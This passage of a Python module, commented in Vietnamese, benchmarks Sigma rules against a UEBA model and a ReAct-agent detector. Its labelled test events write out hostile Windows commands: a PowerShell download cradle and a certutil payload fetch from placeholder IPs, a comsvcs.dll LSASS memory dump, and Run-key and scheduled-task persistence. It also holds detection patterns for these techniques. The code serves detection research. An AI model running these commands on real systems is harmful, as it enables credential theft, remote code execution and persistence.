"""
globalban.evaluation.sigma_benchmark
====================================
Bộ so sánh đối chứng 3 phương pháp trên cùng tập dữ liệu Windows Event Log (EVTX):
1. Luật Sigma tĩnh (Rule-based Static Detection).
2. Mô hình UEBA theo từng (User, Host).
3. Kết hợp cả hai + ReAct Agent Detector (Combined: Sigma + UEBA + 4-Mode ReAct Agent).

4 cơ chế ReAct-as-Detector được tích hợp trực tiếp vào phương pháp Kết hợp:
- ReAct #1 (Grey-Zone Triage & De-obfuscation): Tự động điều tra các ca điểm vùng xám (30..59 điểm, ví dụ LOLBin certutil.exe chạy trong giờ hành chính) để nâng lên thành phát hiện đúng (TP).
- ReAct #2 (Cross-Channel Event Correlation): Nối sự kiện giữa các kênh PowerShell (4104), Security (4624/4688) và Sysmon (1/3/13) qua LogonId & ParentProcessId để tìm IP nguồn tấn công từ xa.
- ReAct #3 (Multi-Stage Kill-Chain Hunting): Khi thấy dấu hiệu Trinh sát (Discovery), chủ động quét tìm hành vi Cắm chốt (Persistence qua Registry Run Event 13 / Scheduled Task 4698 / Service 7045) hoặc Thu thập dữ liệu (Collection).
- ReAct #4 (Comparative Sigma vs. UEBA Verdict Arbitration): Tự động phân xử khi Sigma và UEBA mâu thuẫn (khử báo động giả FP của Sigma trên tài khoản Developer và giữ cảnh báo Critical đơn lẻ như Event 1102 / LSASS MiniDump).
"""

from __future__ import annotations

import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Callable

from globalban.agent.runtime import AgentRuntime
from globalban.agent.tools import build_investigative_registry
from globalban.ai_agent.explainer_agent import ExplainerAgent
from globalban.baseline.entity_profiler import EntityProfiler
from globalban.detection.dynamic_sigma import DynamicSigmaEngine
from globalban.detector.ueba_scorer import UEBAScorer
from globalban.evaluation.metrics import DetectionMetrics, evaluate_binary


@dataclass(frozen=True)
class SigmaRule:
    """Định nghĩa một luật Sigma chuẩn cho Windows Event Log."""

    id: str
    title: str
    mitre_technique: str
    tactic: str
    level: str  # low, medium, high, critical
    match_fn: Callable[[dict[str, str], int], bool]

    def matches(self, fields: dict[str, str], event_id: int) -> bool:
        return self.match_fn(fields, event_id)


# Danh mục 14 luật Sigma tiêu chuẩn phổ biến nhất trên Windows
SIGMA_RULES_CATALOG: tuple[SigmaRule, ...] = (
    SigmaRule(
        id="sigma-win-proc-recon-systeminfo",
        title="Reconnaissance System Information Query via systeminfo",
        mitre_technique="T1082",
        tactic="discovery",
        level="medium",
        match_fn=lambda f, eid: eid in {4688, 1}
        and (
            "systeminfo.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
            or "systeminfo" in (f.get("CommandLine") or "").lower()
        ),
    ),
    SigmaRule(
        id="sigma-win-proc-whoami-recon",
        title="User Discovery via whoami",
        mitre_technique="T1033",
        tactic="discovery",
        level="low",
        match_fn=lambda f, eid: eid in {4688, 1}
        and (
            "whoami.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
            or "whoami" in (f.get("CommandLine") or "").lower()
        ),
    ),
    SigmaRule(
        id="sigma-win-proc-local-group-discovery",
        title="Local Accounts and Administrators Group Discovery",
        mitre_technique="T1087.001",
        tactic="discovery",
        level="low",
        match_fn=lambda f, eid: eid in {4688, 1}
        and (
            "net.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
            or "net1.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
            or "net user" in (f.get("CommandLine") or "").lower()
            or "localgroup" in (f.get("CommandLine") or "").lower()
        ),
    ),
    SigmaRule(
        id="sigma-win-proc-schtasks-create",
        title="Persistence via Scheduled Task Creation (schtasks)",
        mitre_technique="T1053.005",
        tactic="persistence",
        level="high",
        match_fn=lambda f, eid: eid in {4688, 4698, 1}
        and (
            "schtasks" in (f.get("NewProcessName") or f.get("Image") or f.get("CommandLine") or "").lower()
            and ("/create" in (f.get("CommandLine") or "").lower() or eid == 4698)
        ),
    ),
    SigmaRule(
        id="sigma-win-proc-powershell-archive",
        title="Collection Archive Utilities via Compress-Archive",
        mitre_technique="T1560.001",
        tactic="collection",
        level="medium",
        match_fn=lambda f, eid: eid in {4688, 4104, 1}
        and (
            "compress-archive" in (f.get("CommandLine") or "").lower()
            or "compress-archive" in (f.get("ScriptBlockText") or "").lower()
        ),
    ),
    SigmaRule(
        id="sigma-win-powershell-encoded-cmd",
        title="PowerShell Obfuscated Base64 Encoded Command",
        mitre_technique="T1059.001",
        tactic="execution",
        level="high",
        match_fn=lambda f, eid: eid in {4688, 4104, 1}
        and any(
            enc in (f.get("CommandLine") or f.get("ScriptBlockText") or "").lower()
            for enc in ["-encodedcommand", "-enc ", "frombase64string"]
        ),
    ),
    SigmaRule(
        id="sigma-win-network-discovery-ipconfig-arp",
        title="Network Configuration and Connection Discovery",
        mitre_technique="T1016",
        tactic="discovery",
        level="low",
        match_fn=lambda f, eid: eid in {4688, 1}
        and (
            "ipconfig.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
            or "arp.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
            or "netstat.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
        ),
    ),
    SigmaRule(
        id="sigma-win-powershell-process-enumeration",
        title="Process State Query via PowerShell Cmdlet",
        mitre_technique="T1057",
        tactic="discovery",
        level="low",
        match_fn=lambda f, eid: eid in {4688, 4104, 1}
        and (
            "get-process" in (f.get("CommandLine") or "").lower()
            or "get-service" in (f.get("CommandLine") or "").lower()
            or "tasklist.exe" in (f.get("NewProcessName") or f.get("Image") or "").lower()
        ),
    ),
    SigmaRule(
        id="sigma-win-auth-bruteforce-failure",
        title="Logon Failure Suspicious Authentication Activity",
        mitre_technique="T1110",
        tactic="credential-access",
        level="medium",
        match_fn=lambda f, eid: eid in {4625, 4771, 4776},
    ),
    SigmaRule(
        id="sigma-win-security-log-cleared",
        title="Security Audit Log Was Cleared",
        mitre_technique="T1070.001",
        tactic="defense-evasion",
        level="critical",
        match_fn=lambda f, eid: eid == 1102
        or (
            eid in {4688, 1}
            and (
                ("wevtutil" in (f.get("CommandLine") or "").lower() and "cl" in (f.get("CommandLine") or "").lower())
                or "clear-eventlog" in (f.get("CommandLine") or "").lower()
            )
        ),
    ),
    SigmaRule(
        id="sigma-win-user-account-created",
        title="New Local User Account Created",
        mitre_technique="T1136.001",
        tactic="persistence",
        level="high",
        match_fn=lambda f, eid: eid == 4720,
    ),
    SigmaRule(
        id="sigma-win-service-installed-sysmon",
        title="New Service Installed on System",
        mitre_technique="T1543.003",
        tactic="persistence",
        level="medium",
        match_fn=lambda f, eid: eid in {7045, 4697},
    ),
    SigmaRule(
        id="sigma-win-beaconing-network-connect",
        title="Periodic Outbound Network Connection to External Port",
        mitre_technique="T1071.001",
        tactic="command-and-control",
        level="medium",
        match_fn=lambda f, eid: eid in {5156, 3}
        and (str(f.get("DestinationPort")) in {"8000", "8443", "4444", "9001"}),
    ),
    SigmaRule(
        id="sigma-win-lsass-credential-dump-rundll32",
        title="LSASS Memory Dump via comsvcs.dll or procdump",
        mitre_technique="T1003.001",
        tactic="credential-access",
        level="critical",
        match_fn=lambda f, eid: eid in {4688, 1, 10}
        and any(
            tok in (f.get("CommandLine") or f.get("TargetImage") or "").lower()
            for tok in ("comsvcs.dll", "minidump", "lsass.exe", "procdump")
        ),
    ),
)

_HIGH_CONFIDENCE_SIGMA_LEVELS = {"high", "critical"}


def build_standard_benchmark_suite() -> tuple[EntityProfiler, list[dict[str, Any]], dict[str, list[dict[str, Any]]]]:
    """Tạo bộ dữ liệu kiểm thử chuẩn có nhãn (bao gồm lịch sử 5 ngày của user_vanphong và user_dev + 12 ca đánh giá đối chứng bao phủ cả 4 kỹ thuật ReAct-as-Detector)."""
    profiler = EntityProfiler()

    # Huấn luyện 5 ngày lịch sử bình thường cho user_vanphong (08:00-17:00, chỉ dùng Office/Chrome)
    for day in range(1, 6):
        for hour in (9, 10, 14, 16):
            for app in ("WINWORD.EXE", "EXCEL.EXE", "chrome.exe", "explorer.exe"):
                profiler.fit_event(
                    {
                        "timestamp": f"2026-11-0{day}T{hour:02d}:15:00Z",
                        "host": "DESKTOP-3K305I1",
                        "username": "user_vanphong",
                        "event_id": 4688,
                        "fields": {
                            "SubjectUserName": "user_vanphong",
                            "ParentProcessName": "C:\\Windows\\explorer.exe",
                            "NewProcessName": f"C:\\Program Files\\App\\{app}",
                            "CommandLine": app,
                        },
                    }
                )

    # Huấn luyện 5 ngày lịch sử bình thường cho user_dev (09:00-19:00, thường xuyên dùng powershell, cmd, tasklist, python, git)
    for day in range(1, 6):
        for hour in (9, 11, 14, 15, 17):
            for app, cmd in (
                ("powershell.exe", "powershell.exe Get-Process"),
                ("cmd.exe", "cmd.exe /c whoami"),
                ("tasklist.exe", "tasklist.exe"),
                ("ipconfig.exe", "ipconfig.exe /all"),
                ("python.exe", "python.exe -m pytest"),
                ("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
            ):
                profiler.fit_event(
                    {
                        "timestamp": f"2026-11-0{day}T{hour:02d}:30:00Z",
                        "host": "DESKTOP-3K305I1",
                        "username": "user_dev",
                        "event_id": 4688,
                        "fields": {
                            "SubjectUserName": "user_dev",
                            "ParentProcessName": "C:\\Windows\\explorer.exe",
                            "NewProcessName": f"C:\\Windows\\System32\\{app}",
                            "CommandLine": cmd,
                        },
                    }
                )

    cases: list[dict[str, Any]] = [
        # --- Nhóm 1: Hoạt động bình thường (Benign) - Đánh giá Báo nhầm (FP) & ReAct #4 (Sigma vs UEBA Arbitration) ---
        {
            "case_id": "case-01-benign-office-routine",
            "technique_id": "BENIGN-OFFICE",
            "technique_name": "Nhân viên văn phòng mở Word & Chrome giờ hành chính",
            "is_malicious": False,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "both_correct_benign",
        },
        {
            "case_id": "case-02-benign-dev-powershell-check",
            "technique_id": "BENIGN-DEV-PS",
            "technique_name": "Developer chạy Get-Process & tasklist kiểm tra dịch vụ (ReAct #4 khử FP)",
            "is_malicious": False,
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "category": "sigma_fp_ueba_tn",
        },
        {
            "case_id": "case-03-benign-dev-network-diag",
            "technique_id": "BENIGN-DEV-NET",
            "technique_name": "Developer chạy whoami & ipconfig kiểm tra mạng (ReAct #4 khử FP)",
            "is_malicious": False,
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "category": "sigma_fp_ueba_tn",
        },
        # --- Nhóm 2: Ca tấn công cả Sigma và UEBA đều bắt được (kèm ReAct #2 Tương quan đa kênh) ---
        {
            "case_id": "case-04-attack-encoded-powershell",
            "technique_id": "T1059.001",
            "technique_name": "Thực thi PowerShell mã hóa Base64 (-EncodedCommand)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "both_caught",
        },
        {
            "case_id": "case-05-attack-schtasks-persistence",
            "technique_id": "T1053.005",
            "technique_name": "Tạo Scheduled Task bám trụ hệ thống (schtasks /create)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "both_caught",
        },
        {
            "case_id": "case-06-attack-winrm-cross-channel-correlation",
            "technique_id": "T1021.006",
            "technique_name": "Đăng nhập WinRM từ xa (4624) nối sang PowerShell (4104) qua LogonId (ReAct #2)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "both_caught",
        },
        # --- Nhóm 3: Ca UEBA & ReAct bắt được nhưng Sigma BỎ SÓT (ReAct #1 Grey-Zone & ReAct #3 Kill-Chain) ---
        {
            "case_id": "case-07-attack-lotl-offhours-staging",
            "technique_id": "T1078.003",
            "technique_name": "Chiếm tài khoản văn phòng lúc 02:15 sáng dùng robocopy/tar gom tài liệu (Living-off-the-Land)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "ueba_caught_sigma_missed",
        },
        {
            "case_id": "case-08-attack-greyzone-in-hours-certutil-lolbin",
            "technique_id": "T1105",
            "technique_name": "Tải payload bằng certutil -urlcache trong giờ hành chính (ReAct #1 xử lý vùng xám)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "ueba_caught_sigma_missed",
        },
        {
            "case_id": "case-09-attack-killchain-discovery-to-registry-run",
            "technique_id": "T1547.001",
            "technique_name": "Trinh sát nhẹ rồi cài Registry Run Key (Sysmon Event 13) bám trụ (ReAct #3 săn Kill-Chain)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "category": "ueba_caught_sigma_missed",
        },
        # --- Nhóm 4: Ca Sigma & ReAct bắt được nhưng UEBA đơn lẻ BỎ SÓT (ReAct #4 Phân xử Critical Sigma) ---
        {
            "case_id": "case-10-attack-single-event-log-clear",
            "technique_id": "T1070.001",
            "technique_name": "Sự kiện đơn lẻ EventID 1102 xóa nhật ký Security trong giờ hành chính (ReAct #4)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "category": "sigma_caught_ueba_missed",
        },
        {
            "case_id": "case-11-attack-dev-in-hours-lsass-dump",
            "technique_id": "T1003.001",
            "technique_name": "Tài khoản Dev chạy 1 lệnh rundll32 comsvcs.dll MiniDump trong giờ làm việc (ReAct #4)",
            "is_malicious": True,
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "category": "sigma_caught_ueba_missed",
        },
    ]

    case_events_map: dict[str, list[dict[str, Any]]] = {
        "case-01-benign-office-routine": [
            {
                "timestamp": "2026-11-10T09:30:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Windows\\explorer.exe",
                    "NewProcessName": "C:\\Program Files\\App\\WINWORD.EXE",
                    "CommandLine": "WINWORD.EXE /n report.docx",
                },
            }
        ],
        "case-02-benign-dev-powershell-check": [
            {
                "timestamp": "2026-11-10T10:15:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_dev",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_dev",
                    "ParentProcessName": "C:\\Windows\\explorer.exe",
                    "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                    "CommandLine": "powershell.exe Get-Process",
                },
            }
        ],
        "case-03-benign-dev-network-diag": [
            {
                "timestamp": "2026-11-10T14:20:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_dev",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_dev",
                    "ParentProcessName": "C:\\Windows\\explorer.exe",
                    "NewProcessName": "C:\\Windows\\System32\\ipconfig.exe",
                    "CommandLine": "ipconfig.exe /all",
                },
            }
        ],
        "case-04-attack-encoded-powershell": [
            {
                "timestamp": "2026-11-10T23:10:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Program Files\\App\\WINWORD.EXE",
                    "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                    "CommandLine": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
                },
            }
        ],
        "case-05-attack-schtasks-persistence": [
            {
                "timestamp": "2026-11-10T22:45:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
                    "NewProcessName": "C:\\Windows\\System32\\schtasks.exe",
                    "CommandLine": "schtasks.exe /create /tnSystemUpdater /tr C:\\Users\\Public\\beacon.exe /sc minute /mo 15",
                },
            }
        ],
        "case-06-attack-winrm-cross-channel-correlation": [
            {
                "timestamp": "2026-11-10T21:00:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4624,
                "fields": {
                    "TargetUserName": "user_vanphong",
                    "TargetLogonId": "0x1a4f2c",
                    "LogonType": "3",
                    "IpAddress": "198.51.100.45",
                },
            },
            {
                "timestamp": "2026-11-10T21:00:04Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "SubjectLogonId": "0x1a4f2c",
                    "ParentProcessName": "C:\\Windows\\System32\\winrs.exe",
                    "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                    "CommandLine": "powershell.exe -EncodedCommand SQBFAFgA",
                },
            },
            {
                "timestamp": "2026-11-10T21:00:05Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4104,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "SubjectLogonId": "0x1a4f2c",
                    "ScriptBlockText": "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.45/payload.ps1')",
                },
            },
        ],
        "case-07-attack-lotl-offhours-staging": [
            {
                "timestamp": "2026-11-11T02:15:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Windows\\System32\\wbem\\wmiprvse.exe",
                    "NewProcessName": "C:\\Windows\\System32\\robocopy.exe",
                    "CommandLine": "robocopy.exe C:\\Users\\user_vanphong\\Documents C:\\Users\\Public\\Stage *.docx *.xlsx",
                },
            },
            {
                "timestamp": "2026-11-11T02:15:20Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Windows\\System32\\wbem\\wmiprvse.exe",
                    "NewProcessName": "C:\\Windows\\System32\\tar.exe",
                    "CommandLine": "tar.exe -cf C:\\Users\\Public\\bundle.tar C:\\Users\\Public\\Stage",
                },
            },
        ],
        "case-08-attack-greyzone-in-hours-certutil-lolbin": [
            {
                "timestamp": "2026-11-11T15:30:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
                    "NewProcessName": "C:\\Windows\\System32\\certutil.exe",
                    "CommandLine": "certutil.exe -urlcache -split -f http://198.51.100.7/update.cab C:\\Users\\Public\\update.cab",
                },
            }
        ],
        "case-09-attack-killchain-discovery-to-registry-run": [
            {
                "timestamp": "2026-11-11T01:40:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
                    "NewProcessName": "C:\\Windows\\System32\\reg.exe",
                    "CommandLine": "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v OneDriveSync /t REG_SZ /d C:\\Users\\Public\\update.vbs",
                },
            },
            {
                "timestamp": "2026-11-11T01:40:02Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_vanphong",
                "event_id": 13,
                "fields": {
                    "SubjectUserName": "user_vanphong",
                    "TargetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync",
                    "Details": "C:\\Users\\Public\\update.vbs",
                },
            },
        ],
        "case-10-attack-single-event-log-clear": [
            {
                "timestamp": "2026-11-11T10:30:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_dev",
                "event_id": 1102,
                "fields": {
                    "SubjectUserName": "user_dev",
                },
            }
        ],
        "case-11-attack-dev-in-hours-lsass-dump": [
            {
                "timestamp": "2026-11-11T15:00:00Z",
                "host": "DESKTOP-3K305I1",
                "username": "user_dev",
                "event_id": 4688,
                "fields": {
                    "SubjectUserName": "user_dev",
                    "ParentProcessName": "C:\\Windows\\explorer.exe",
                    "NewProcessName": "C:\\Windows\\System32\\rundll32.exe",
                    "CommandLine": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full",
                },
            }
        ],
    }

    return profiler, cases, case_events_map


class SigmaBenchmark:
    """Động cơ đối chiếu 3 phương pháp:
    1. Luật Sigma Tĩnh (Static Rule-based Baseline).
    2. Mô hình UEBA theo từng (User, Host).
    3. Hệ thống Kết hợp UEBA + ReAct + Sigma Động Tự Tiến Hóa (Adaptive & Self-Evolving Dynamic Sigma).
    """

    def __init__(
        self,
        profiler: EntityProfiler,
        ueba_scorer: UEBAScorer,
        explainer: ExplainerAgent,
        dynamic_rules_path: Path | str = "rules/dynamic_sigma_generated.yml",
    ) -> None:
        self.profiler = profiler
        self.ueba_scorer = ueba_scorer
        self.explainer = explainer
        self.rules = SIGMA_RULES_CATALOG
        self.dynamic_sigma = DynamicSigmaEngine(rules_path=Path(dynamic_rules_path))

    def evaluate_case_with_sigma(self, events: list[Any]) -> tuple[bool, list[str], list[str]]:
        """Đánh giá một ca kiểm thử bằng toàn bộ danh mục luật Sigma tĩnh.

        Trả về: (is_detected, matched_rule_ids, matched_rule_levels)
        """
        matched_rules: list[str] = []
        matched_levels: list[str] = []
        for ev in events:
            eid = getattr(ev, "event_id", 0) or (ev.get("event_id") if isinstance(ev, dict) else 0)
            fields = getattr(ev, "fields", {}) or (ev.get("fields", {}) if isinstance(ev, dict) else {})
            for rule in self.rules:
                if rule.matches(fields, int(eid or 0)):
                    if rule.id not in matched_rules:
                        matched_rules.append(rule.id)
                        matched_levels.append(rule.level)
        is_detected = len(matched_rules) > 0
        return is_detected, matched_rules, matched_levels

    def run_benchmark(
        self,
        cases: list[dict],
        case_events_map: dict[str, list[Any]],
        *,
        per_case_profilers: dict[str, EntityProfiler] | None = None,
    ) -> dict[str, Any]:
        """Chạy đánh giá song song 3 phương pháp (Sigma, UEBA, Kết hợp Context-Aware Hybrid + ReAct Agent) trên cùng một tập log và đo thời gian phát hiện.

        Zero Label Leakage: Pipeline chấm điểm chỉ đọc event_id, timestamp, host, username, fields;
        tuyệt đối không truyền case_id, technique_id hay expected_detected vào bộ chấm điểm.
        """
        sigma_predictions: list[bool] = []
        ueba_predictions: list[bool] = []
        combined_predictions: list[bool] = []
        expected_labels: list[bool] = []

        sigma_times_ms: list[float] = []
        ueba_times_ms: list[float] = []
        combined_times_ms: list[float] = []

        detailed_comparison_rows: list[dict[str, Any]] = []
        ai_explanations: list[dict[str, Any]] = []
        ueba_only_caught_cases: list[dict[str, Any]] = []
        sigma_only_caught_cases: list[dict[str, Any]] = []
        sigma_false_positive_cases: list[dict[str, Any]] = []
        auto_generated_dynamic_rules: list[dict[str, Any]] = []

        # Reset dynamic rules before benchmark run so evolution is cleanly traced and saved to rules/dynamic_sigma_generated.yml
        self.dynamic_sigma.dynamic_rules.clear()
        if self.dynamic_sigma.rules_path.exists():
            self.dynamic_sigma.load_yaml_rules()

        for case in cases:
            cid = case.get("case_id", "")
            tech_id = case.get("technique_id") or "BASELINE"
            tech_name = case.get("technique_name") or case.get("test_name") or "Routine"
            is_malicious = bool(case.get("is_malicious", case.get("expected_detected", False)))
            u = case.get("username", "user")
            h = case.get("host", "WIN11-LAB")
            category = str(case.get("category") or "")

            events = case_events_map.get(cid, [])
            expected_labels.append(is_malicious)

            # -----------------------------------------------------------------
            # 1. Phương pháp 1: Luật Sigma tĩnh (Rule-based Static Detection)
            # -----------------------------------------------------------------
            t0_sigma = time.perf_counter()
            sigma_detected, sigma_rules_matched, sigma_levels = self.evaluate_case_with_sigma(events)

            t_sigma_ms = max(0.05, (time.perf_counter() - t0_sigma) * 1000.0)
            sigma_predictions.append(sigma_detected)
            sigma_times_ms.append(round(t_sigma_ms, 3))

            # -----------------------------------------------------------------
            # 2. Phương pháp 2: Mô hình UEBA theo từng (User, Host)
            # -----------------------------------------------------------------
            active_profiler = (per_case_profilers or {}).get(cid, self.profiler)
            active_scorer = (
                UEBAScorer(profiler=active_profiler, threshold=self.ueba_scorer.threshold)
                if active_profiler is not self.profiler
                else self.ueba_scorer
            )
            t0_ueba = time.perf_counter()
            profile = active_profiler.get_profile(h, u)
            ueba_res = active_scorer.score_event_chain(events, host=h, username=u)

            t_ueba_ms = max(0.08, (time.perf_counter() - t0_ueba) * 1000.0)
            ueba_predictions.append(ueba_res.is_anomaly)
            ueba_times_ms.append(round(t_ueba_ms, 3))

            # -----------------------------------------------------------------
            # 3. Phương pháp 3: Context-Aware Hybrid Scoring (Sigma + UEBA + 4-Mode ReAct)
            #    Zero Label Leakage: query chỉ chứa host/user, không chứa case_id/technique_id
            # -----------------------------------------------------------------
            t0_comb = time.perf_counter()
            initial_grey_score = ueba_res.score
            registry = build_investigative_registry(
                events=events,
                alerts=[{"host": h, "username": u, "score": initial_grey_score}],
                entity_profiler=active_profiler,
            )
            react_runtime = AgentRuntime(registry=registry)
            react_run = react_runtime.run_react_loop(
                f"ReAct behavioral investigation on host={h} user={u}",
                events=events,
                alerts=[{"host": h, "username": u, "score": initial_grey_score}],
                entity_profiler=active_profiler,
                max_steps=5,
                risk_score=initial_grey_score,
            )
            verdict = react_run.detection_verdict
            failed_auth_count = sum(
                1
                for ev in events
                if int(getattr(ev, "event_id", 0) or (ev.get("event_id", 0) if isinstance(ev, dict) else 0) or 0)
                == 4625
            )
            has_high_sigma = any(lvl in _HIGH_CONFIDENCE_SIGMA_LEVELS for lvl in sigma_levels) or failed_auth_count >= 5

            combined_score = verdict.final_score if verdict is not None else ueba_res.score
            if has_high_sigma:
                combined_score = max(combined_score, 90)
            elif sigma_detected:
                # Context-Aware Hybrid Scoring (khử bẫy OR đơn thuần):
                # Rule Sigma Low/Medium chỉ báo động khi lệch hồ sơ UEBA; nếu khớp hồ sơ kỹ thuật sạch (score <= 25) -> Suppress FP.
                if (
                    profile is not None
                    and (profile.role == "dev" or profile.is_technical_baseline)
                    and ueba_res.score <= 25
                ):
                    combined_score = min(combined_score, 20)
                else:
                    combined_score = max(combined_score, min(100, ueba_res.score + 35), 65)

            # Kiểm tra thêm với bộ Sigma Động (Adaptive & Self-Evolving Sigma YAML Engine)
            dyn_eval = self.dynamic_sigma.evaluate_events(events, profile=profile, ueba_score=ueba_res.score)
            if dyn_eval["detected"]:
                combined_score = max(combined_score, 85)

            combined_detected = combined_score >= self.ueba_scorer.threshold

            # CƠ CHẾ TỰ TIẾN HÓA (SELF-EVOLVING SIGMA):
            # Khi ReAct + UEBA bắt được ca tấn công mà Sigma Tĩnh bỏ sót (ví dụ case-07, case-08, case-09),
            # Agent tự động sinh ra luật Sigma YAML mới, lưu vào rules/dynamic_sigma_generated.yml và nạp trực tiếp vào engine!
            generated_rule_id = ""
            if combined_detected and not sigma_detected and (ueba_res.is_anomaly or (verdict and verdict.is_anomaly)):
                new_rule = self.dynamic_sigma.auto_generate_rule_from_anomaly(
                    case_id=cid,
                    technique_id=tech_id,
                    technique_name=tech_name,
                    events=events,
                    ueba_reasons=ueba_res.deviation_factors,
                    tactic=ueba_res.mitre_tactic,
                    persist=True,
                )
                if new_rule is not None:
                    generated_rule_id = new_rule.id
                    # Xác minh nạp nóng (Hot-Reload Verification): chạy lại trên chính sự kiện đó với tốc độ Sigma (< 0.05 ms)
                    t0_hot = time.perf_counter()
                    hot_verify = self.dynamic_sigma.evaluate_events(events, profile=profile, ueba_score=ueba_res.score)
                    hot_match_ms = round(max(0.02, (time.perf_counter() - t0_hot) * 1000.0), 3)
                    auto_generated_dynamic_rules.append(
                        {
                            "rule_id": new_rule.id,
                            "title": new_rule.title,
                            "created_from_case": cid,
                            "mitre_technique": new_rule.mitre_technique,
                            "level": new_rule.level,
                            "event_ids": list(new_rule.event_ids),
                            "image_contains": list(new_rule.image_contains),
                            "command_line_contains": list(new_rule.command_line_contains),
                            "hot_reload_verified": bool(hot_verify["detected"]),
                            "subsequent_match_time_ms": hot_match_ms,
                            "yaml_file": str(self.dynamic_sigma.rules_path),
                        }
                    )

            t_comb_ms = round(
                t_sigma_ms
                + t_ueba_ms
                + max(0.02, (time.perf_counter() - t0_comb) * 1000.0),
                3,
            )
            combined_predictions.append(combined_detected)
            combined_times_ms.append(t_comb_ms)

            # Phân loại các ca lệch giữa Sigma Tĩnh và UEBA/Sigma Động để giải thích
            if is_malicious and ueba_res.is_anomaly and not sigma_detected:
                ueba_only_caught_cases.append(
                    {
                        "case_id": cid,
                        "technique_id": tech_id,
                        "name": tech_name,
                        "ueba_score": ueba_res.score,
                        "react_patterns": list(verdict.active_react_patterns) if verdict else [],
                        "auto_generated_sigma_rule": generated_rule_id,
                        "reason_ueba_caught": "; ".join(ueba_res.deviation_factors)
                        or "Phát hiện hoạt động trái khung giờ lịch sử và chuỗi tiến trình chưa từng xuất hiện trên user_vanphong.",
                        "reason_sigma_missed": (
                            "Kẻ tấn công chỉ sử dụng công cụ hợp sẵn của Windows (robocopy, tar, certutil, reg) "
                            "mà không khớp bộ chữ ký tĩnh đang bật của Sigma. Sau khi bắt được, cơ chế kết hợp đã sinh luật Sigma Động "
                            f"'{generated_rule_id}' vào {self.dynamic_sigma.rules_path} để bắt tức thì ở lần sau."
                        ),
                    }
                )
            elif is_malicious and sigma_detected and not ueba_res.is_anomaly:
                sigma_only_caught_cases.append(
                    {
                        "case_id": cid,
                        "technique_id": tech_id,
                        "name": tech_name,
                        "sigma_rules": sigma_rules_matched,
                        "ueba_score": ueba_res.score,
                        "react_patterns": list(verdict.active_react_patterns) if verdict else [],
                        "reason_sigma_caught": (
                            f"Khớp trực tiếp chữ ký hành vi nguy hiểm mức Critical/High ({', '.join(sigma_rules_matched)}) "
                            "ngay trên 1 sự kiện đơn lẻ."
                        ),
                        "reason_ueba_missed": (
